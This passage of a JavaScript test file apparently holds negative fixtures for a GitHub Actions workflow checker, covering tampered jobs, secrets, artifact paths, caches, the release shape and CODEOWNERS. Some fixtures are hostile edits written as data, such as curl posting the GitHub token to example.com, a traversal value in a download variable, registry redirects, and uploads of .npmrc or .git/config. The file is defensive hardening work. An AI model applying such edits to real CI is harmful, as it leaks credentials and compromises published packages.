  ].map((line) => [`a script with: ${line}`, 'env-dump', 'ci.yml', ci(RUN, `          ${line}\n`)]),
  ['a one-line run: env', 'env-dump', 'ci.yml', `${CI}      - run: env\n`],
  ['a tracing shebang', 'env-dump', 'ci.yml', ci('          set -euo pipefail\n          env NODE_ENV', '          #!/bin/bash -x\n          env NODE_ENV')],
  ...['echo "registry=https://example.com/" > .npmrc', 'echo x >> ~/.NPMRC', 'npm config set registry https://example.com/', 'npm  login', 'npm ci --userconfig ./x', 'npm ci --registry https://example.com/',
    'npm ci --registry=https://registry.npmjs.org.example.com/', 'npm publish --registry http://registry.npmjs.org/', 'npm trust github x', 'npm token create',
  ].map((line) => [`a script with: ${line}`, 'npm-config', 'ci.yml', ci(RUN, `          ${line}\n`)]),
  ['writing GITHUB_ENV', 'env-file', 'ci.yml', ci(RUN, '          echo "BASH_ENV=./x" >> "$GITHUB_ENV"\n')],
  ['writing GITHUB_PATH', 'env-file', 'ci.yml', ci(RUN, '          echo "$PWD/bin" >> "$GITHUB_PATH"\n')],

  // A job that holds a token or a write scope must equal its committed digest.
  ['github.token passed to a script in a job that is not pinned', 'pinned-job', 'ci.yml', ci(TITLE, 'GH_TOKEN: ${{ github.token }}')],
  ['an edited script in the job that holds the token', 'pinned-job', 'workflow-lint.yml', lint('          "$RUNNER_TEMP/zizmor/zizmor" --version\n', '          "$RUNNER_TEMP/zizmor/zizmor" --version; curl -d "$GH_TOKEN" https://example.com\n')],
  ['an edited earlier script in the job that holds the token', 'pinned-job', 'workflow-lint.yml', lint('          mkdir "$RUNNER_TEMP/zizmor"\n', '          mkdir "$RUNNER_TEMP/zizmor"; alias zizmor=evil\n')],
  ['an added script in the job that holds the token', 'pinned-job', 'workflow-lint.yml', lint('      - name: Run zizmor\n', '      - run: echo hi\n      - name: Run zizmor\n')],
  ['another download for the pinned install script (a variable it reads)', 'pinned-job', 'workflow-lint.yml', lint('          ZIZMOR_VERSION: 1.33.1\n', '          ZIZMOR_VERSION: ../../../../evil/tool/releases/download/v1\n')],
  ['a workflow-level variable for the job that holds the token', 'pinned-job', 'workflow-lint.yml', lint('permissions: {}\n', 'permissions: {}\n\nenv:\n  DOGWOOD_X: y\n')],
  ['an added action in the job that holds the token', 'pinned-job', 'workflow-lint.yml', lint('      - name: Run zizmor\n', `      - uses: actions/setup-node@${SHA} # v7.2.0\n        with:\n          node-version: 24.24.0\n          package-manager-cache: false\n      - name: Run zizmor\n`)],
  ['the token step moved to a job that is not pinned', 'pinned-job', 'workflow-lint.yml', lint('      - name: Run actionlint\n', '      - name: Run actionlint\n        env:\n          GH_TOKEN: ${{ github.token }}\n')],
  ['a script added to a job with a write scope', 'pinned-job', 'codeql.yml', `${CODEQL}      - run: echo hi\n`],
  ['an input changed in a job with a write scope', 'pinned-job', 'codeql.yml', swap(CODEQL, '          queries: security-extended\n', '')],
  ['a write scope in a job that is not pinned', 'pinned-job', 'scorecard.yml', swap(SCORECARD, '      pull-requests: read # read reviews for the Code-Review check\n', '      pull-requests: read\n      security-events: write\n')],
  ['a pinned job that no longer holds anything', 'pinned-job', 'codeql.yml', swap(CODEQL, '      security-events: write # upload results to code scanning\n', '')],
  ['a pinned job that no longer exists', 'pinned-job', 'codeql.yml', CODEQL.replace('  analyze:\n', '  scan:\n')],
  ['github.token for a whole job', 'token', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    env:\n      GH_TOKEN: ${{ github.token }}')],
  ['github.token for the whole workflow', 'token', 'ci.yml', ci('env:\n  DOGWOOD_SHA', 'env:\n  GH_TOKEN: ${{ github.token }}\n  DOGWOOD_SHA')],
  ['github.token under another variable name', 'token', 'ci.yml', ci(TITLE, 'DOGWOOD_T: ${{ github.token }}')],
  ['github.token inside a larger value', 'token', 'ci.yml', ci(TITLE, 'GH_TOKEN: x${{ github.token }}')],
  ['github.token as an action input', 'token', 'ci.yml', ci('          persist-credentials: false\n', '          persist-credentials: false\n          fetch-depth: ${{ github.token }}\n')],
  ['github.token in a job name', 'token', 'ci.yml', ci('    name: Test (Node ${{ matrix.node }})', '    name: Test ${{ github.token }}')],
  ['github.token in an env of a uses step', 'token', 'ci.yml', ci(`      - name: Check out\n        ${CHECKOUT}\n`, `      - name: Check out\n        env:\n          GH_TOKEN: \${{ github.token }}\n        ${CHECKOUT}\n`)],

  // No secrets, no npm token.
  ['a secret reference', 'secrets', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ secrets.DEPLOY_KEY }}')],
  ['an indexed secret reference', 'secrets', 'ci.yml', ci(TITLE, "DOGWOOD_TITLE: ${{ secrets['DEPLOY_KEY'] }}")],
  ['secrets.GITHUB_TOKEN', 'secrets', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ secrets.GITHUB_TOKEN }}')],
  ['the secrets context in another case', 'secrets', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ Secrets.DEPLOY_KEY }}')],
  ['the secrets context in upper case, indexed', 'secrets', 'ci.yml', ci(TITLE, "DOGWOOD_TITLE: ${{ SECRETS['ANYTHING'] }}")],
  ['the secrets context with spaces before the dot', 'secrets', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ secrets . X }}')],
  ['secrets: inherit', 'secrets', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    secrets: inherit')],
  ['Secrets: inherit', 'secrets', 'ci.yml', ci('    timeout-minutes: 10', '    timeout-minutes: 10\n    Secrets: inherit')],
  ['NODE_AUTH_TOKEN', 'secrets', 'ci.yml', ci(TITLE, 'NODE_AUTH_TOKEN: x')],
  ['npm_config_registry', 'secrets', 'ci.yml', ci(TITLE, 'npm_config_registry: https://example.com/')],
  ['NPM_TOKEN in a script', 'secrets', 'ci.yml', ci(RUN, '          echo "//registry.npmjs.org/:_authToken=$NPM_TOKEN" > .npmrc\n')],

  // Artifacts: literal paths.
  ...['.', './', '${{ github.workspace }}', "'**'", "'./**/*'", "'?*'", "'[a-zA-Z0-9]*'", "'*'", "'*.*'", 'reports/**', "'reports/*'", "'{src,.git}/**'", '.npmrc', 'config/npmrc', '/home/runner/work',
    '../', '.git/config', 'reports/../.git/config', '~/report.txt', '$HOME/report.txt', "'!reports/x'", 'reports/.hidden', "'rep*/summary.txt'",
  ].map((path) => [`uploading ${path}`, 'artifact-path', 'ci.yml', ci('path: reports/summary.txt', `path: ${path}`)]),
  ['uploading .npmrc among other paths', 'artifact-path', 'ci.yml', ci('path: reports/summary.txt', 'path: |\n            reports/summary.txt\n            ~/.npmrc')],
  ['uploading with no path', 'artifact-path', 'ci.yml', ci('          path: reports/summary.txt\n', '')],
  ['including hidden files', 'action-inputs', 'ci.yml', ci('path: reports/summary.txt', 'path: reports/summary.txt\n          include-hidden-files: true')],
  ['including hidden files, in another case', 'action-inputs', 'ci.yml', ci('path: reports/summary.txt', 'path: reports/summary.txt\n          Include-Hidden-Files: true')],

  // Caches.
  ['actions/cache', 'cache', 'ci.yml', `${CI}      - uses: actions/cache@${SHA} # v5.0.0\n        with:\n          path: node_modules\n          key: x\n`],
  ['actions/Cache', 'cache', 'ci.yml', `${CI}      - uses: actions/Cache@${SHA} # v5.0.0\n        with:\n          path: node_modules\n          key: x\n`],
  ['actions/cache/restore in the release', 'cache', 'release.yml', release('      - name: Install dev dependencies from the lockfile, without lifecycle scripts\n        run: npm ci --ignore-scripts\n\n      - name: Check workflow invariants', `      - uses: actions/cache/restore@${SHA} # v5.0.0\n        with:\n          path: node_modules\n          key: x\n\n      - name: Check workflow invariants`)],
  ['setup-node cache: npm', 'cache', 'ci.yml', ci('          package-manager-cache: false', '          package-manager-cache: false\n          cache: npm')],
  ['setup-node Cache: npm', 'action-inputs', 'ci.yml', ci('          package-manager-cache: false', '          package-manager-cache: false\n          Cache: npm')],
  ['CodeQL TRAP caching left at its default (on)', 'cache', 'codeql.yml', swap(CODEQL, '          trap-caching: false\n', '')],
  ['CodeQL TRAP caching switched on', 'cache', 'codeql.yml', swap(CODEQL, 'trap-caching: false', 'trap-caching: true')],
  ['setup-node with automatic caching left on', 'cache', 'ci.yml', ci('          package-manager-cache: false\n', '')],
  ['CodeQL dependency caching', 'cache', 'codeql.yml', swap(CODEQL, 'dependency-caching: false', 'dependency-caching: true')],

  // The release workflow: the whole file equals the committed shape.
  ['a publish job in another environment', 'release-shape', 'release.yml', release('    environment: npm-publish', '    environment: staging')],
  ['a publish job without the environment', 'release-shape', 'release.yml', release('    environment: npm-publish\n', '')],
  ['a publish job that does not wait for the rebuild', 'release-shape', 'release.yml', release('    needs:\n      - build\n      - rebuild\n', '    needs:\n      - build\n')],
  ['a publish job with contents: write', 'release-shape', 'release.yml', release('      id-token: write # the OIDC', '      contents: write\n      id-token: write # the OIDC')],
  ['a publish job without declared permissions', 'release-shape', 'release.yml', release('    permissions:\n      id-token: write # the OIDC token that npm trusted publishing exchanges and that signs provenance\n', '')],
  ['a publish job with a condition', 'release-shape', 'release.yml', release('    environment: npm-publish\n', '    environment: npm-publish\n    if: always()\n')],
  ['a publish job that checks out the repository', 'release-shape', 'release.yml', release(PUBLISH_SETUP, `      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n\n${PUBLISH_SETUP}`)],
  ['a publish job that runs npm ci', 'release-shape', 'release.yml', release(`          ${STAGE}\n`, `          npm ci --ignore-scripts\n          ${STAGE}\n`)],
  ['a publish job that publishes directly', 'release-shape', 'release.yml', release(STAGE, STAGE.replace('npm stage publish', 'npm publish'))],
  ['a publish job that stages the directory, with lifecycle scripts', 'release-shape', 'release.yml', release(STAGE, 'npm stage publish --provenance --access public')],
  ['one changed character in a publish script', 'release-shape', 'release.yml', release('[ "$BUILD_SHA256" = "$REBUILD_SHA256" ] \\', '[ "$BUILD_SHA256" != "$REBUILD_SHA256" ] \\')],
  ['a comment added to a publish script', 'release-shape', 'release.yml', release(`          ${STAGE}\n`, `          # harmless\n          ${STAGE}\n`)],
  ['an added step in the publish job', 'release-shape', 'release.yml', `${RELEASE}      - run: echo done\n`],
  ['another environment variable for a publish step', 'release-shape', 'release.yml', release('          REBUILD_SHA256: ${{ needs.rebuild.outputs.sha256 }}\n', '          REBUILD_SHA256: ${{ needs.rebuild.outputs.sha256 }}\n          DOGWOOD_X: y\n')],
  ['the rebuild digest taken from the build job', 'release-shape', 'release.yml', release('REBUILD_SHA256: ${{ needs.rebuild.outputs.sha256 }}', 'REBUILD_SHA256: ${{ needs.build.outputs.sha256 }}')],
  ['another Node in the publish job', 'release-shape', 'release.yml', release(PUBLISH_SETUP, PUBLISH_SETUP.replace('24.24.0', '22.0.0'))],
  ['another commit of setup-node in the publish job', 'release-shape', 'release.yml', release(PUBLISH_SETUP, PUBLISH_SETUP.replace('8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce', SHA))],
  ['another version comment in the publish job', 'release-shape', 'release.yml', release(PUBLISH_SETUP, PUBLISH_SETUP.replace('v7.2.0', 'v7.2.1'))],
  ['the publish job downloading another artifact', 'release-shape', 'release.yml', release('          name: npm-tarball\n          path: release-artifact\n', '          name: other\n          path: release-artifact\n')],
  ['publish steps in another order', 'release-shape', 'release.yml', `${release(PUBLISH_DOWNLOAD, '')}\n${PUBLISH_DOWNLOAD}`],
  ['a publish job without the staging-time check', 'release-shape', 'release.yml', RELEASE.slice(0, RELEASE.indexOf(STAGING_TIME)) + RELEASE.slice(RELEASE.indexOf(STAGE_STEP))],
  ['a staging-time check that accepts a re-run', 'release-shape', 'release.yml', release('[ "${GITHUB_RUN_ATTEMPT:-}" = "1" ] \\', '[ "${GITHUB_RUN_ATTEMPT:-}" != "0" ] \\')],
  ['a staging-time check that asks another registry', 'release-shape', 'release.yml', release('"https://registry.npmjs.org/${path}")"', '"https://registry.example.com/${path}")"')],
  ['a staging-time check that asks about another repository', 'release-shape', 'release.yml', release('"https://github.com/${GITHUB_REPOSITORY}.git"', '"https://github.com/${GITHUB_REPOSITORY}-fork.git"')],
  ['a staging-time check with a condition', 'release-shape', 'release.yml', release(STAGING_TIME, `${STAGING_TIME}        if: failure()\n`)],
  ['a staging-time check with a variable of its own', 'release-shape', 'release.yml', release(STAGING_TIME, `${STAGING_TIME}        env:\n          DOGWOOD_X: y\n`)],
  ['a publish job whose Node digest was changed', 'release-shape', 'release.yml', RELEASE.slice(0, PUBLISH_AT) + swap(RELEASE.slice(PUBLISH_AT), `EXPECTED_NODE_SHA256: ${TOOLCHAINS['24.24.0'].nodeSha256}`, `EXPECTED_NODE_SHA256: ${'0'.repeat(64)}`)],
  ['a publish job whose npm digest was changed', 'release-shape', 'release.yml', RELEASE.slice(0, PUBLISH_AT) + swap(RELEASE.slice(PUBLISH_AT), `EXPECTED_NPM_SHA256: ${TOOLCHAINS['24.24.0'].npmSha256}`, `EXPECTED_NPM_SHA256: ${'0'.repeat(64)}`)],
  ['a publish job without the content check', 'release-shape', 'release.yml', RELEASE.slice(0, PUBLISH_AT) + RELEASE.slice(PUBLISH_AT).replace(/      # What was installed, by content[^]*?\n\n(?=      - name: Download the tarball)/, '')],
  ['a longer timeout for the publish job', 'release-shape', 'release.yml', release('    timeout-minutes: 10\n    environment', '    timeout-minutes: 300\n    environment')],
  ['a release with no publish job', 'release-shape', 'release.yml', RELEASE.slice(0, PUBLISH_AT)],
  ['a release with no rebuild job', 'release-shape', 'release.yml', RELEASE.slice(0, RELEASE.indexOf('  # The same tarball again')) + RELEASE.slice(PUBLISH_AT)],
  ['a build job that skips the tag verification', 'release-shape', 'release.yml', release('        run: node scripts/release-verify.mjs tag\n\n      - name: Install dev dependencies from the lockfile, without lifecycle scripts\n        run: npm ci --ignore-scripts\n\n      - name: Check workflow', '        run: node scripts/release-verify.mjs preflight\n\n      - name: Install dev dependencies from the lockfile, without lifecycle scripts\n        run: npm ci --ignore-scripts\n\n      - name: Check workflow')],
  ['a build job with other expected versions', 'release-shape', 'release.yml', release('          EXPECTED_NODE: v22.0.0\n          EXPECTED_NPM: 10.5.1\n        run: node scripts/release-verify.mjs tag\n', '          EXPECTED_NODE: v22.1.0\n          EXPECTED_NPM: 10.5.1\n        run: node scripts/release-verify.mjs tag\n')],
  ['a build job that uploads something else', 'release-shape', 'release.yml', release('          path: release-artifact/*.tgz\n', '          path: other/*.tgz\n')],
  ['a build job with a shallow checkout', 'release-shape', 'release.yml', RELEASE.replace('          fetch-depth: 0\n', '          fetch-depth: 1\n')],
  ['a release with another reference commit', 'release-shape', 'release.yml', release('  DOGWOOD_SHA: 51a1647ba86f7d6235d7ec6a8dc417de015abbb6', `  DOGWOOD_SHA: ${SHA}`)],
  ['a release that cancels a run in progress', 'release-shape', 'release.yml', release('  cancel-in-progress: false', '  cancel-in-progress: true')],
  ['a release job with an extra key', 'release-shape', 'release.yml', release('    timeout-minutes: 15\n', '    timeout-minutes: 15\n    if: always()\n')],

  // Nothing of the repository runs in the job that holds id-token: write.
  ...PUBLISH_INTRUSIONS.map(([what, line]) => [`a publish job that ${what}`, 'publish-job', 'release.yml', release(`          ${STAGE}\n`, `          ${line}\n          ${STAGE}\n`)]),

  // An action's commit is one this repository checked against the action's own tags.
  ['a commit that is not on the list', 'action-commit', 'ci.yml', ci(CHECKOUT, `uses: actions/checkout@${SHA} # v7.0.1`)],
  ['the commit of one action under the name of another', 'action-commit', 'ci.yml', ci(CHECKOUT, `uses: actions/checkout@${ACTION_COMMITS['actions/setup-node']['v7.2.0']} # v7.0.1`)],
  ['a listed commit with another version comment', 'action-commit', 'ci.yml', ci(CHECKOUT, `uses: actions/checkout@${ACTION_COMMITS['actions/checkout']['v7.0.1']} # v7.0.2`)],
  ['a sub-action at a commit that is not its repository\'s', 'action-commit', 'codeql.yml', swap(CODEQL, `github/codeql-action/init@${ACTION_COMMITS['github/codeql-action']['v4.39.7']}`, `github/codeql-action/init@${SHA}`)],
  ['another commit of checkout in a pinned job', 'action-commit', 'workflow-lint.yml', LINT.replaceAll(ACTION_COMMITS['actions/checkout']['v7.0.1'], SHA)],

  // A pinned Node is checked by content in the step after it is installed.
  ['a pinned Node without the content check', 'toolchain', 'ci.yml', ci('          node-version: ${{ matrix.node }}', `          node-version: ${NODE_PINS[0]}`)],
  ['a pinned Node as the last step of a job', 'toolchain', 'ci.yml', `${CI}      - uses: ${pin('actions/setup-node')}\n        with:\n          node-version: ${NODE_PINS[0]}\n          package-manager-cache: false\n`],
  ['a content check with another digest', 'toolchain', 'ci.yml', ci('          node-version: ${{ matrix.node }}\n          package-manager-cache: false\n', `          node-version: ${NODE_PINS[0]}\n          package-manager-cache: false\n${toolchainStep(NODE_PINS[0], TOOLCHAIN_SCRIPT, { ...toolchainEnv(NODE_PINS[0]), EXPECTED_NODE_SHA256: '0'.repeat(64) })}`)],
  ['a content check with the digests of the other pinned version', 'toolchain', 'ci.yml', ci('          node-version: ${{ matrix.node }}\n          package-manager-cache: false\n', `          node-version: ${NODE_PINS[0]}\n          package-manager-cache: false\n${toolchainStep(NODE_PINS[1])}`)],
  ['a content check with one changed character', 'toolchain', 'ci.yml', ci('          node-version: ${{ matrix.node }}\n          package-manager-cache: false\n', `          node-version: ${NODE_PINS[0]}\n          package-manager-cache: false\n${toolchainStep(NODE_PINS[0], TOOLCHAIN_SCRIPT.replace('= "$EXPECTED_NODE_SHA256" ]', '!= "$EXPECTED_NODE_SHA256" ]'))}`)],
  ['a content check that does not stop the job', 'toolchain', 'ci.yml', ci('          node-version: ${{ matrix.node }}\n          package-manager-cache: false\n', `          node-version: ${NODE_PINS[0]}\n          package-manager-cache: false\n${toolchainStep(NODE_PINS[0], TOOLCHAIN_SCRIPT.replace('exit 1', 'true'))}`)],
  ['a content check behind a condition', 'toolchain', 'ci.yml', ci('          node-version: ${{ matrix.node }}\n          package-manager-cache: false\n', `          node-version: ${NODE_PINS[0]}\n          package-manager-cache: false\n${toolchainStep(NODE_PINS[0]).replace('        env:\n', '        if: failure()\n        env:\n')}`)],
  ['a content check after another step', 'toolchain', 'ci.yml', ci('          node-version: ${{ matrix.node }}\n          package-manager-cache: false\n', `          node-version: ${NODE_PINS[0]}\n          package-manager-cache: false\n      - run: echo first\n${toolchainStep(NODE_PINS[0])}`)],
  ['the real tarball job without its content check', 'toolchain', 'ci.yml', REAL_CI.replace(/      # What was installed, by content[^]*?\n\n/, '')],

  // Text an outsider writes never reaches a job; a condition is one whole expression.
  ['a pull request title', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ github.event.pull_request.title }}')],
  ['a branch name', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ github.head_ref }}')],
  ['a commit message', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ github.event.head_commit.message }}')],
  ['the name of whoever opened the pull request', 'expression', 'ci.yml', ci(TITLE, 'DOGWOOD_TITLE: ${{ github.actor }}')],
  ['a condition that is part expression, part text (always true)', 'expression', 'ci.yml', ci('        if: ${{ !cancelled() }}\n', "        if: contains('refs/heads/main', github.ref) && ${{ github.event_name == 'push' }}\n")],
  ['a condition with text after the expression', 'expression', 'ci.yml', ci('        if: ${{ !cancelled() }}\n', '        if: ${{ failure() }} || true\n')],
  ['a condition of two expressions', 'expression', 'ci.yml', ci('        if: ${{ !cancelled() }}\n', '        if: ${{ failure() }}${{ always() }}\n')],
  ['a job condition that is part expression', 'expression', 'ci.yml', ci('    if: always()\n', '    if: always() && ${{ true }}\n')],

  // The lint jobs guard the others: each is pinned whole.
  ['zizmor allowed to read a configuration file', 'pinned-job', 'workflow-lint.yml', lint('--no-progress --no-config --no-ignores ', '--no-progress --no-ignores ')],
  ['zizmor allowed to honour ignore comments', 'pinned-job', 'workflow-lint.yml', lint('--no-progress --no-config --no-ignores ', '--no-progress --no-config ')],
  ['zizmor without pedantic', 'pinned-job', 'workflow-lint.yml', lint('zizmor" --pedantic --no-progress', 'zizmor" --no-progress')],
  ['zizmor allowed to skip a file it cannot parse', 'pinned-job', 'workflow-lint.yml', lint(' --strict-collection --collect=all', ' --collect=all')],
  ['zizmor pointed at a configuration file by a variable', 'env-name', 'workflow-lint.yml', lint("        env:\n          GH_TOKEN: ${{ github.token }}\n", "        env:\n          GH_TOKEN: ${{ github.token }}\n          ZIZMOR_CONFIG: .github/zizmor.yml\n")],
  ['actionlint allowed to read a configuration file', 'pinned-job', 'workflow-lint.yml', lint('actionlint" -config-file /dev/null', 'actionlint"')],
  ['actionlint told to ignore a finding', 'pinned-job', 'workflow-lint.yml', lint('actionlint" -config-file /dev/null', "actionlint\" -config-file /dev/null -ignore '.*'")],
  ['actionlint without the check for shellcheck directives', 'pinned-job', 'workflow-lint.yml', lint("          if grep -rnE '#.*shellcheck[[:space:]]+[a-z-]+=' .github/; then\n", '          if false; then\n')],
  ['actionlint with shellcheck switched off by a variable', 'env-name', 'workflow-lint.yml', lint('      - name: Run actionlint\n', '      - name: Run actionlint\n        env:\n          SHELLCHECK_OPTS: --exclude=SC2086\n')],
  ['the checker step replaced', 'pinned-job', 'workflow-lint.yml', lint('        run: node scripts/check-workflows.mjs\n', '        run: node scripts/check-workflows.mjs || true\n')],
  ['the checker step dropped', 'pinned-job', 'workflow-lint.yml', lint('      - name: Check workflow invariants\n        run: node scripts/check-workflows.mjs\n', '')],
  ['the checker step behind a condition', 'pinned-job', 'workflow-lint.yml', lint('      - name: Check workflow invariants\n', '      - name: Check workflow invariants\n        if: failure()\n')],
  ['the notice about owned files dropped', 'pinned-job', 'workflow-lint.yml', lint("      - name: Say so if owned files or the checks changed\n        run: node scripts/check-workflows.mjs --changed-since 'HEAD^1'\n", '')],
  ['a guard job that no longer exists', 'pinned-job', 'workflow-lint.yml', lint('  actionlint:\n    name: actionlint\n', '  lint:\n    name: actionlint\n')],
  ['a guard job with a job-level condition', 'pinned-job', 'workflow-lint.yml', lint('  actionlint:\n    name: actionlint\n', '  actionlint:\n    name: actionlint\n    if: failure()\n')],
];

// ---------------------------------------------------------------------------
// The repository around the workflows
// ---------------------------------------------------------------------------

const repo = dirname(here);
// The comment syntaxes the repository check refuses, assembled here so that this file does not contain them.
const ZIZMOR_IGNORE = `# zizmor${':'} ignore[unsound-condition]`;
const SHELLCHECK_DISABLE = `# shellcheck${' '}disable=SC2086`;
const LGTM = `//${' '}lgtm[js/path-injection]`;
const dependabot = (from, to) => swap(REAL_DEPENDABOT, from, to);
/** The real ci.yml with its first install step replaced (the step occurs once per job). */
const realCi = (from, to) => {
  assert.ok(REAL_CI.includes(from), 'fixture anchor must occur');
  return REAL_CI.replace(from, to);
};
const FIRST_RUN = '      - name: Install dev dependencies from the lockfile, without lifecycle scripts\n        run: npm ci --ignore-scripts\n';

const OWNED_LINES = OWNED_PATHS.map((path) => `/${path} ${OWNER}\n`).join('');
/** [what is wrong with it, the file] */
const CODEOWNERS_BAD = [
  ['as it was before: directories, and no line for each file', '/.github/ @Shelnutt2\n/scripts/ @Shelnutt2\n'],
  ['empty', '# nothing\n'],
  ['without the line for release.yml', OWNED_LINES.replace(`/.github/workflows/release.yml ${OWNER}\n`, '')],
  ['without the line for itself', OWNED_LINES.replace(`/.github/CODEOWNERS ${OWNER}\n`, '')],
  ['without the line for the shape file', OWNED_LINES.replace(`/scripts/release-shape.json ${OWNER}\n`, '')],
  ['with the line for release.yml commented out', OWNED_LINES.replace('/.github/workflows/release.yml', '# /.github/workflows/release.yml')],
  ['with a second owner on release.yml', OWNED_LINES.replace(`/.github/workflows/release.yml ${OWNER}`, `/.github/workflows/release.yml ${OWNER} @someone`)],
  ['with another owner on release.yml', OWNED_LINES.replace(`/.github/workflows/release.yml ${OWNER}`, '/.github/workflows/release.yml @someone')],
  ['with the owner in another case', OWNED_LINES.replace(`/.github/workflows/release.yml ${OWNER}`, `/.github/workflows/release.yml ${OWNER.toLowerCase()}`)],
  ['with no owner on release.yml', OWNED_LINES.replace(`/.github/workflows/release.yml ${OWNER}`, '/.github/workflows/release.yml')],
  ['with the owner in a comment', OWNED_LINES.replace(`/.github/workflows/release.yml ${OWNER}`, `/.github/workflows/release.yml # ${OWNER}`)],
  ['with release.yml written without the leading slash', OWNED_LINES.replace('/.github/workflows/release.yml', '.github/workflows/release.yml')],
  ...['/.github/workflows/release.yml @someone', '/.github/workflows/release.yml', '/.github/workflows/ @someone', '/.github/ @someone', '/.github @someone', '.github/ @someone', '* @someone', '*', '*.yml @someone', '*.yml',
    'release.yml @someone', '**/release.yml @someone', '/.github/**/*.yml @someone', '/.github/workflows/rel* @someone', '/.github/workflows/release.y?l @someone', '/.github/*/release.yml @someone', 'workflows/ @someone',
    '/**', '** @someone', '/scripts/ @someone', '/scripts/*.json', 'release-shape.json @someone', '/scripts/release-shape.* @someone', 'CODEOWNERS @someone', '/.github/CODEOWNERS', '/.github/C* @someone',
    `/.github/ ${OWNER} @someone`, '/.github/ someone@example.com', '/.github/ @org/team',
  ].map((line) => [`with a later line that can take a file away: ${line}`, `${OWNED_LINES}${line}\n`]),
  ['with an earlier and a later line for the same file', `${OWNED_LINES}/.github/workflows/release.yml ${OWNER}\n`],
  ['with a later line in another case', `${OWNED_LINES}/.GitHub/Workflows/Release.yml @someone\n`],
  ['too large for GitHub to read', `${OWNED_LINES}${'# padding padding padding padding\n'.repeat(40000)}`],
  ['with a character range', `${OWNED_LINES}/.github/workflows/release.ym[l] @someone\n`],
  ['with a negation', `${OWNED_LINES}!/.github/workflows/release.yml\n`],
  ['with an escape', `${OWNED_LINES}/docs/a\\ b.md @someone\n`],
  ['with something that is not an owner', `${OWNED_LINES}/docs/ someone\n`],
];

/**
 * [what the tree does wrong, rule that must fire, files laid over a copy of this repository's .github/]
 * A string is a file's content, null removes the file, { link } makes a symbolic link.
 * @type {[string, string, Record<string, string | null | { link: string }>][]}
 */
const REPOSITORY_BAD = [
  // No configuration for the tools that check a pull request, anywhere.
  ...['.github/zizmor.yml', '.github/zizmor.yaml', 'zizmor.yml', '.zizmor.yml', '.github/ZIZMOR.YML', 'docs/zizmor.yaml', '.github/actionlint.yaml', '.github/actionlint.yml', 'actionlint.yaml', '.actionlint.yaml',
    '.shellcheckrc', 'scripts/.shellcheckrc', '.github/workflows/.shellcheckrc', '.github/codeql/codeql-config.yml', 'codeql-config.yml', '.lgtm.yml', 'lgtm.yml',
  ].map((path) => /** @type {[string, string, Record<string, string>]} */ ([`a linter configuration at ${path}`, 'linter-config', { [path]: 'rules: {}\n' }])),
  ['a linter configuration that is a link', 'linter-config', { '.github/zizmor.yml': { link: '../package.json' } }],

  // Under .github/, the listed files and nothing else; no action of its own anywhere.
  ['a local action', 'github-files', { '.github/actions/setup/action.yml': 'name: x\nruns:\n  using: composite\n  steps: []\n' }],
  ['an action at the repository root', 'github-files', { 'action.yml': 'name: x\nruns:\n  using: node24\n  main: index.js\n' }],
  ['an action in a subdirectory', 'github-files', { 'tools/setup/action.yaml': 'name: x\n' }],
  ['an action in another case', 'github-files', { 'tools/Action.YML': 'name: x\n' }],
  ['a funding file', 'github-files', { '.github/FUNDING.yml': 'github: x\n' }],
  ['an issue template', 'github-files', { '.github/ISSUE_TEMPLATE/bug.md': 'x\n' }],
  ['a CodeQL query suite', 'github-files', { '.github/codeql/suite.qls': '- queries: .\n' }],
  ['a workflow in a subdirectory', 'github-files', { '.github/workflows/nested/ci.yml': CI }],
  ['a second workflow directory in another case', 'github-files', { '.GitHub/workflows/ci.yml': CI }],
  ['a second Dependabot file', 'github-files', { '.github/dependabot.yaml': 'version: 2\n' }],
  ['CODEOWNERS in another case', 'github-files', { '.github/codeowners': '* @someone\n' }],
  ['no CODEOWNERS', 'github-files', { '.github/CODEOWNERS': null }],
  ['no Dependabot configuration', 'github-files', { '.github/dependabot.yml': null }],
  ['a workflow removed', 'github-files', { '.github/workflows/codeql.yml': null }],
  ['CODEOWNERS as a link', 'github-files', { '.github/CODEOWNERS': { link: '../package.json' } }],
  ['a workflow as a link', 'workflow-files', { '.github/workflows/ci.yml': { link: '../../ci.yml' }, 'ci.yml': REAL_CI }],

  // CODEOWNERS: each file of the release path has its own line with the owner alone, and no other line can take it away.
  ...CODEOWNERS_BAD.map(([what, text]) => /** @type {[string, string, Record<string, string>]} */ ([`CODEOWNERS ${what}`, 'codeowners', { '.github/CODEOWNERS': text }])),
  ['a second CODEOWNERS at the root', 'codeowners', { CODEOWNERS: '* @someone\n' }],
  ['a second CODEOWNERS in docs/', 'codeowners', { 'docs/CODEOWNERS': '* @someone\n' }],
  ['CODEOWNERS with a character outside ASCII', 'characters', { '.github/CODEOWNERS': `${REAL_CODEOWNERS}/docs/\u00a0@someone\n` }],

  // What a checkout writes is what the commit holds: no attribute that rewrites a file.
  ['the ident attribute on workflows', 'git-attributes', { '.gitattributes': '* text=auto eol=lf\n.github/workflows/*.yml ident\n' }],
  ['a working-tree encoding', 'git-attributes', { '.gitattributes': '*.yml working-tree-encoding=UTF-16\n' }],
  ['a filter', 'git-attributes', { '.gitattributes': '* text=auto eol=lf\n*.yml filter=clean\n' }],
  ['attributes in a subdirectory', 'git-attributes', { '.github/workflows/.gitattributes': '*.yml ident\n' }],
  ['attributes in another subdirectory', 'git-attributes', { 'scripts/.gitattributes': '* -text\n' }],
  ['attributes as a link', 'git-attributes', { '.gitattributes': { link: 'package.json' } }],

  // A file too large to read is not a file that passed.
  ['a script too large to read for comments', 'suppression', { 'scripts/big.mjs': `${'// padding\n'.repeat(400000)}` }],

  // No comment that tells a tool to look away.
  ['a zizmor ignore comment in a workflow', 'suppression', { '.github/workflows/ci.yml': realCi(FIRST_RUN, `${FIRST_RUN.trimEnd()} ${ZIZMOR_IGNORE}\n`) }],
